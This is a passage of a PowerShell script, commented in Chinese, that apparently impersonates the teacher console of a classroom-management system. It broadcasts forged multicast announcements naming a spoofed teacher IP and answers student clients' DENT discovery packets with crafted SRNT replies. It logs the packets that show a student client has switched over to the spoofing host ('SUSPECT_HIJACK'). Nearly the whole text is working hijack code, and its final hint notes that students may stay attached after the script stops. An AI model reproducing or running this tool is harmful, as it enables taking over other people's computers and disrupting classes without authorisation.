Write-Host '[info] 判据：RX 里 tag=ANNO 且 +0x08=0，或 tag=MESS 且 +0x0C=本方冒充 IP，即对方已改挂'
Write-Host ''

if ([string]::IsNullOrWhiteSpace($logDir)) { $logDir = Split-Path -Parent $LogPath }
if ([string]::IsNullOrWhiteSpace($logDir)) { $logDir = (Get-Location).Path }

$groupAddr = [System.Net.IPAddress]::Parse($Group)
$groupEp   = [System.Net.IPEndPoint]::new($groupAddr, $Port)
$ooncEp    = [System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse('224.50.50.42'), 4705)

$udp        = $null
$dentSock   = $null
$logWriter  = $null
$joined     = $false
$listenState = 'nolisten'      # ok / degraded / nolisten —— 写进 CSV 的 Note

$sentCount = 0
$sendErr   = 0
$recvCount = 0
$suspectCount = 0
$dentCount = 0
$srntCount = 0
$ooncCount = 0
$ooncErr   = 0

try {
    # ---- CSV（UTF-8 带 BOM，Excel 直接开不乱码；目录自建）
    [void][System.IO.Directory]::CreateDirectory($logDir)
    $enc = [System.Text.UTF8Encoding]::new($true)
    $logWriter = [System.IO.StreamWriter]::new($LogPath, $false, $enc)
    $logWriter.AutoFlush = $true
    $script:LogWriter = $logWriter
    $logWriter.WriteLine('Timestamp,Kind,Src,Dst,Len,Tag,Off08,Off0C,Off14,Off20,Note')

    # ---- 组播 socket：能听就 bind（先 bind 后 join）再收发同一个；听不了就只发
    $udp = [System.Net.Sockets.UdpClient]::new()
    if ($NoListen) {
        $listenState = 'nolisten'
        $udp.MulticastLoopback = $true
        Write-Host '[info] -NoListen：只发包，不 bind、不 join 组播' -ForegroundColor Green
    } else {
        if ($ReuseAddr) {
            $udp.Client.SetSocketOption([System.Net.Sockets.SocketOptionLevel]::Socket, [System.Net.Sockets.SocketOptionName]::ReuseAddress, $true)
        }
        $bound = $false
        try {
            $udp.Client.Bind([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($BindIp), $ListenPort))
            $bound = $true
            $listenState = 'ok'
            $actualPort = $ListenPort
            try { $actualPort = ([System.Net.IPEndPoint]$udp.Client.LocalEndPoint).Port } catch { }
            Write-Host ("[info] 已绑定 {0}:{1}（listen=ok）" -f $BindIp, $actualPort) -ForegroundColor Green
            Write-Host '[info] LISTEN=ok'
        } catch {
            $listenState = 'degraded'
            Write-Host ("[warn] BIND-FAILED：绑定 {0}:{1} 失败，降级为只发（CSV 里记 listen=degraded）。原因：{2}" -f $BindIp, $ListenPort, $_.Exception.Message) -ForegroundColor Yellow
            Write-Host '[warn] LISTEN=degraded'
            try { $udp.Close() } catch { }
            $udp = [System.Net.Sockets.UdpClient]::new()
        }

        # 先 bind 后 join
        if ($bound) {
            try {
                if ($BindIp -eq '0.0.0.0') { $udp.JoinMulticastGroup($groupAddr) }
                else { $udp.JoinMulticastGroup($groupAddr, [System.Net.IPAddress]::Parse($BindIp)) }
                $joined = $true
                Write-Host ('[info] 已加入组播 {0}' -f $Group) -ForegroundColor Green
                if ($ListenPort -ne $Port) {
                    Write-Host ("[warn] 监听端口 {0} ≠ 组播端口 {1}：收不到 225.2.2.1:{1} 的组播，只能拿到本端口的零星报文" -f $ListenPort, $Port) -ForegroundColor Yellow
                }
            } catch {
                Write-Host ("[warn] 加入组播 {0} 失败，继续只发不收：{1}" -f $Group, $_.Exception.Message) -ForegroundColor Yellow
            }
        }
        $udp.MulticastLoopback = $true
    }

    # ---- DENT 应答 socket（独占 4705；抢不到不致命）
    if ($dentEnabled) {
        $dentSock = [System.Net.Sockets.UdpClient]::new()
        try {
            $dentSock.Client.Bind([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($BindIp), $script:DENT_PORT))
            Write-Host ("[info] DENT 应答已开启：绑定 {0}:{1}" -f $BindIp, $script:DENT_PORT) -ForegroundColor Green
            Write-Host '[info] DENT-REPLY=BOUND'
        } catch {
            Write-Host ("[warn] 绑定 {0}:{1} 失败，DENT 应答不可用，继续只做公告（可能是 StudentMain 已占用）。原因：{2}" -f $BindIp, $script:DENT_PORT, $_.Exception.Message) -ForegroundColor Yellow
            Write-Host '[warn] DENT-REPLY=BIND-FAILED'
            try { $dentSock.Close() } catch { }
            $dentSock = $null
        }
    }

    # ---- 主循环：一个线程里同时干「按间隔发」和「把收到的都读掉」
    $txSrcText = ''
    $swatch     = [System.Diagnostics.Stopwatch]::StartNew()
    $deadlineMs = [int64]$Seconds * 1000
    $nextSendMs = [int64]0
    $nextOoncMs = [int64]0
    $pollBase   = [int]$IntervalMs
    if ($AlsoOonc -and $OoncIntervalMs -lt $pollBase) { $pollBase = [int]$OoncIntervalMs }
    $pollMs     = [int][Math]::Max(5, [Math]::Min(20, [int]($pollBase / 4)))
    $lastStatMs = [int64]0

    while ($swatch.ElapsedMilliseconds -lt $deadlineMs) {
        $nowMs = $swatch.ElapsedMilliseconds

        # ---- A 公告
        if ($nowMs -ge $nextSendMs) {
            try {
                [void]$udp.Send($anno, $anno.Length, $groupEp)
                $sentCount++
                if (-not $txSrcText) {
                    try { $txSrcText = ([System.Net.IPEndPoint]$udp.Client.LocalEndPoint).ToString() } catch { }
                    if (-not $txSrcText) { $txSrcText = ('{0}:{1}' -f $effectiveSrcIp, $Port) }
                }
                Write-LogRow -Kind 'TX' -Src $txSrcText -Dst ('{0}:{1}' -f $Group, $Port) -Bytes $anno -Note ('announce #{0} adv={1} listen={2}' -f $sentCount, $advText, $listenState)
            } catch {
                $sendErr++
                if ($sendErr -le 3) { Write-Host ("[warn] ANNO 发送失败：{0}" -f $_.Exception.Message) -ForegroundColor Yellow }
            }
            $nextSendMs = $nowMs + $IntervalMs
        }

        # ---- F OONC 通道（224.50.50.42:4705，44 字节心跳）
        if ($AlsoOonc -and $nowMs -ge $nextOoncMs) {
            try {
                [void]$udp.Send($ooncPkt, $ooncPkt.Length, $ooncEp)
                $ooncCount++
                if (-not $txSrcText) {
                    try { $txSrcText = ([System.Net.IPEndPoint]$udp.Client.LocalEndPoint).ToString() } catch { }
                    if (-not $txSrcText) { $txSrcText = ('{0}:{1}' -f $effectiveSrcIp, $Port) }
                }
                Write-LogRow -Kind 'TX' -Src $txSrcText -Dst '224.50.50.42:4705' -Bytes $ooncPkt -Note ('oonc #{0} adv={1} off1C={2} listen={3}' -f $ooncCount, $advText, (Get-FieldHex $ooncPkt 0x1C 4), $listenState)
            } catch {
                $ooncErr++
                if ($ooncErr -le 3) { Write-Host ("[warn] OONC 发送失败：{0}" -f $_.Exception.Message) -ForegroundColor Yellow }
            }
            $nextOoncMs = $nowMs + $OoncIntervalMs
        }

        # ---- B 监听组播
        if ($joined) {
            $drain = 0
            while ($drain -lt 64) {
                $avail = 0
                try { $avail = $udp.Available } catch { break }
                if ($avail -le 0) { break }
                $drain++
                $rep = [System.Net.IPEndPoint]::new([System.Net.IPAddress]::Any, 0)
                try { $data = $udp.Receive([ref]$rep) } catch { break }

                $recvCount++
                $srcTxt = '{0}:{1}' -f $rep.Address.ToString(), $rep.Port
                $tag = ''
                if ($data.Length -ge 4) { $tag = [System.Text.Encoding]::ASCII.GetString($data, 0, 4) }
                $h08 = Get-FieldHex $data 0x08 4
                $h0C = Get-FieldHex $data 0x0C 4
                $h14 = Get-FieldHex $data 0x14 4
                $h20 = Get-FieldHex $data 0x20 4

                $note = ''
                $suspect = $false
                if ($tag -eq 'ANNO') {
                    if ($h08 -eq '00000000') {
                        $suspect = $true
                        $note = 'SUSPECT_HIJACK 学生角色公告：对方把我方当教师'
                    } elseif ($h14 -eq $advHex) {
                        $note = 'self-loop 本机公告回环'
                    } else {
                        $note = 'other-teacher 其它教师公告（Off14 非本方）'
                    }
                } elseif ($tag -eq 'MESS') {
                    if ($h0C -eq $advHex) {
                        $suspect = $true
                        $note = 'SUSPECT_HIJACK MESS +0x0C 回显本方冒充 IP'
                    } else {
                        $note = 'MESS +0x0C 非本方'
                    }
                } elseif ($tag -eq 'DENT') {
                    $note = 'DENT 出现在组播端口（异常）'
                }

                Write-LogRow -Kind 'RX' -Src $srcTxt -Dst ('{0}:{1}' -f $Group, $Port) -Bytes $data -Note $note
                if ($suspect) {
                    $suspectCount++
                    Write-Suspect -Src $srcTxt -Tag $tag -Len $data.Length -Hex08 $h08 -Hex14 $h14 -Why $note
                }
            }
        }

        # ---- C DENT → SRNT
        if ($null -ne $dentSock) {
            $drain2 = 0
            while ($drain2 -lt 32) {
                $avail2 = 0
                try { $avail2 = $dentSock.Available } catch { break }
                if ($avail2 -le 0) { break }
                $drain2++
                $drep = [System.Net.IPEndPoint]::new([System.Net.IPAddress]::Any, 0)
                try { $d = $dentSock.Receive([ref]$drep) } catch { break }

                $srcTxt = '{0}:{1}' -f $drep.Address.ToString(), $drep.Port
                $tag = ''
                if ($d.Length -ge 4) { $tag = [System.Text.Encoding]::ASCII.GetString($d, 0, 4) }

                if ($tag -eq 'DENT' -and $d.Length -eq $script:DENT_LEN) {
                    $dentCount++
                    $guid = New-Object byte[] 16
                    [Array]::Copy($d, 0x0C, $guid, 0, 16)
                    $cnt = New-Object byte[] 4
                    [Array]::Copy($d, 0x24, $cnt, 0, 4)
                    $srnt = New-SrntPacket -Guid $guid -CounterBytes $cnt

                    $dstPort = $script:DENT_PORT
                    if ($DentReplyToSourcePort) { $dstPort = $drep.Port }
                    $dstEp = [System.Net.IPEndPoint]::new($drep.Address, $dstPort)

                    $back = ''
                    try {
                        [void]$dentSock.Send($srnt, $srnt.Length, $dstEp)
                        $srntCount++
                        $back = 'ok'
                    } catch {
                        $back = 'FAIL ' + $_.Exception.Message
                    }

                    $note = ('DENT->SRNT cnt=0x{0} guid={1} dst={2} {3}' -f (ConvertTo-HexString $cnt), (ConvertTo-HexString $guid), $dstEp.ToString(), $back)
                    Write-LogRow -Kind 'DENT' -Src $srcTxt -Dst ('{0}:{1}' -f $effectiveSrcIp, $script:DENT_PORT) -Bytes $d -Note $note
                    Write-Host ("[dent] {0}  DENT {1}B  cnt=0x{2}  ->  SRNT 42B  dst={3}  {4}" -f (Get-Date -Format 'HH:mm:ss.fff'), $d.Length, (ConvertTo-HexString $cnt), $dstEp.ToString(), $back) -ForegroundColor Cyan
                } else {
                    $note = 'non-DENT'
                    if ($tag -eq 'SRNT') { $note = ('SRNT cnt=0x{0}' -f (Get-FieldHex $d 0x1C 4)) }
                    Write-LogRow -Kind 'RX4705' -Src $srcTxt -Dst ('{0}:{1}' -f $effectiveSrcIp, $script:DENT_PORT) -Bytes $d -Note $note
                }
            }
        }

        # ---- 状态行
        if (($nowMs - $lastStatMs) -ge 5000) {
            $lastStatMs = $nowMs
            $ooncPart = ''
            if ($AlsoOonc) { $ooncPart = ('  OONC {0}' -f $ooncCount) }
            Write-Host ("[stat] t={0,5:N1}s  ANNO {1}  收到 {2}  改挂命中 {3}  DENT {4}/SRNT {5}{6}  listen={7}" -f ($nowMs / 1000.0), $sentCount, $recvCount, $suspectCount, $dentCount, $srntCount, $ooncPart, $listenState)
        }

        Start-Sleep -Milliseconds $pollMs
    }
} finally {
    $script:LogWriter = $null
    if ($null -ne $logWriter) { try { $logWriter.Dispose() } catch { } }
    if ($null -ne $dentSock)  { try { $dentSock.Close() } catch { } }
    if ($null -ne $udp) {
        try { if ($joined) { $udp.DropMulticastGroup($groupAddr) } } catch { }
        try { $udp.Close() } catch { }
    }
}

Write-Host ''
$ooncSummary = ''
if ($AlsoOonc) { $ooncSummary = ('，OONC {0} 份（失败 {1}）' -f $ooncCount, $ooncErr) }
Write-Host ("[done] ANNO {0} 份（失败 {1}），收到 {2} 帧（改挂命中 {3}），DENT {4}/SRNT {5}{6}，listen={7}" -f $sentCount, $sendErr, $recvCount, $suspectCount, $dentCount, $srntCount, $ooncSummary, $listenState) -ForegroundColor Green
Write-Host ("[log] {0}" -f $LogPath)
Write-Host '[hint] 改挂确证看 CSV：Kind=RX 且 (Tag=MESS 且 Off0C=本方 IP) 或 (Tag=ANNO 且 Off08=00000000)'
Write-Host '[hint] 恢复：停掉本脚本后学生可能仍挂在本方 IP 上，需重启 StudentMain 或等它重新发现真教师'

if ($sentCount -eq 0) { exit 4 }
exit 0
